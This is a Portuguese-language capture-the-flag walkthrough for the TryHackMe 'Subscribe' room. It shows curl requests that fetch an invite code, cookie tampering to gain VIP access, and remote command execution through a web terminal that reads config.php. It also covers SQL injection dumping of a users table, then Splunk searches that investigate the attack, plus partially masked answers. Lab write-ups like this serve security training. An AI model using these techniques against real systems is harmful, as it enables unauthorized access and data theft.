# Subscribe

Sala: [TryHack3M: Subscribe](https://tryhackme.com/room/subscribe)

Inicie a **Lab Machine** e conecte uma AttackBox ou uma máquina própria à VPN. O objetivo é reativar o cadastro e investigar o ataque nos registros do Splunk. Substitua o endereço abaixo pelo IP mostrado na sua sala:

```bash
export IP=<IP_DA_SALA>
nmap -Pn -sT -sV -p22,80,8000,8089,40009 "$IP"
```

## Recuperar o convite e a conta de visitante

Abra a página principal e a tela `/sign_up.php`. O JavaScript `/js/invite.js` mostra que o código de convite é pedido por POST a `/inviteCode1337HM.php` quando o domínio é `capture3millionsubscribers.thm`. Faça a requisição com esse `Host`, `Origin` e `Referer`:

```bash
curl -s "http://$IP/js/invite.js"
curl -s -X POST "http://$IP/inviteCode1337HM.php" \
  -H 'Host: capture3millionsubscribers.thm' \
  -H 'Origin: http://capture3millionsubscribers.thm' \
  -H 'Referer: http://capture3millionsubscribers.thm/sign_up.php'
```

Use o código retornado em `/sign_up.php`. A resposta exibe as credenciais da conta `guest@hackme.thm`. Guarde a senha para entrar em `/login.php`.

## Encontrar o token e restaurar o cadastro

Depois do login, o servidor define o cookie `isVIP=false`. A aplicação usa esse valor para controlar o acesso à sala de treinamento avançado. Altere-o para `true` apenas na sua sessão de teste e visite `/advanced_red_teaming.php`. O código da página revela um iframe apontando para `/BBF813FA941496FCE961EBA46D754FF3.php`. Seu terminal envia comandos ao endpoint `/run_machine_hackme.php`.

Execute primeiro `whoami` e `ls`, depois leia `config.php`:

```bash
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=whoami'
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=ls'
curl -sG "http://$IP/run_machine_hackme.php" \
  -H 'Host: hackme.thm' --data-urlencode 'command=cat config.php'
```

O arquivo informa o token e o endereço do painel administrativo na porta 40009. Acesse `/public/html/login.php` nesse serviço e envie o token no formulário. A segunda tela usa `/api/login.php` para autenticar o administrador. Antes de escolher o utilitário de SQL injection, consulte no Splunk o campo `user_agent` com `index=* | stats count by user_agent`; o nome do utilitário aparece nos eventos do ataque. Use-o para testar a entrada `username` e enumerar a tabela `users` do banco `hackme`. Uma requisição de exemplo para salvar em `login.req`:

```http
POST /api/login.php HTTP/1.1
Host: admin1337special.hackme.thm:40009
Content-Type: application/json

{"username":"admin","password":"test"}
```

Associe `admin1337special.hackme.thm` ao IP da sala em `/etc/hosts`. Defina o caminho do utilitário identificado no log e execute:

```bash
FERRAMENTA_SQLI='<EXECUTAVEL_DO_UTILITARIO_IDENTIFICADO>'
"$FERRAMENTA_SQLI" -r login.req -p username --batch -D hackme -T users --dump
```

Entre no painel com a conta `admin` recuperada. Em **Manage Registrations**, selecione **Sign up** e clique em **Set Options**. Ao voltar à página principal, o redirecionamento para `fireworks10123123bb11210231/index.php` mostra a flag.

## Investigar o ataque no Splunk

Abra `http://<IP_DA_SALA>:8000`, entre com as credenciais fornecidas na tarefa e ajuste o período para **All time**. Estas buscas SPL revelam, respectivamente, o volume total, os agentes HTTP, o IP associado ao agente suspeito e a quantidade de eventos desse IP:

```spl
index=* | stats count
index=* | stats count by user_agent
index=* user_agent="<USER_AGENT_IDENTIFICADO>" | stats count by source_ip
index=* source_ip="<IP_ENCONTRADO>" | stats count
```

Inspecione também os eventos do IP, especialmente as requisições de login e os campos com o payload SQL. O nome da tabela consultada pelo invasor aparece na consulta extraída dos registros; não confunda essa tabela com a tabela `users` do banco administrativo usada na recuperação do painel.

```spl
index=* source_ip="<IP_ENCONTRADO>" | table _time uri _raw
```

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | I have successfully started the machine. | Sem resposta; clique em **Check** |
| 1 | 2 | What is the invite code for the hackme.thm website? | `VkX...` |
| 1 | 3 | What is the password for the user guest@hackme.thm? | `wed...` |
| 1 | 4 | What is the secure token for accessing the admin panel? | `ACC...` |
| 1 | 5 | What is the flag value after enabling the registration feature and getting 3M subscribers on the platform? | `Try...` |
| 1 | 6 | How many logs are ingested in the Splunk instance? | `105...` |
| 1 | 7 | What is the web hacking tool used by the attacker to exploit the vulnerability on the website? | `sql...` |
| 1 | 8 | How many total events were observed related to the attack? | `1...` |
| 1 | 9 | What is the observed IP address of the attacker? | `83....` |
| 1 | 10 | How many events were observed from the attacker’s IP? | `1...` |
| 1 | 11 | What is the table used by the attacker to execute the attack? | `Try...` |
| 1 | 12 | I have successfully completed the room. | Sem resposta; clique em **Check** |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.

[Voltar à série](README.md)
